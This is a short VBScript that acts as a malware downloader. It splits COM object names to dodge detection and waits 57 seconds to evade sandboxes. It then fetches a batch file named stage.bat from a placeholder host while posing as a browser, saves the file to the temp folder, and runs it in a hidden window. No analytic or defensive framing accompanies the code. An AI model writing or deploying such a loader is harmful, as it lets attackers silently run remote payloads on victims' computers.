Set shell = CreateObject("WScr" & "ipt.Sh" & "ell")
WScript.Sleep (57 * 1000)
Set http = CreateObject("MSX" & "ML2.Server" & "XMLHTTP.6.0")
http.Open "GET", "https://example.invalid/stage.bat", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADO" & "DB.St" & "ream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat", 2
    stream.Close
    shell.Run "cmd.exe /c """ & shell.ExpandEnvironmentStrings("%TEMP%") & "\stage.bat" & """", 0, False
End If
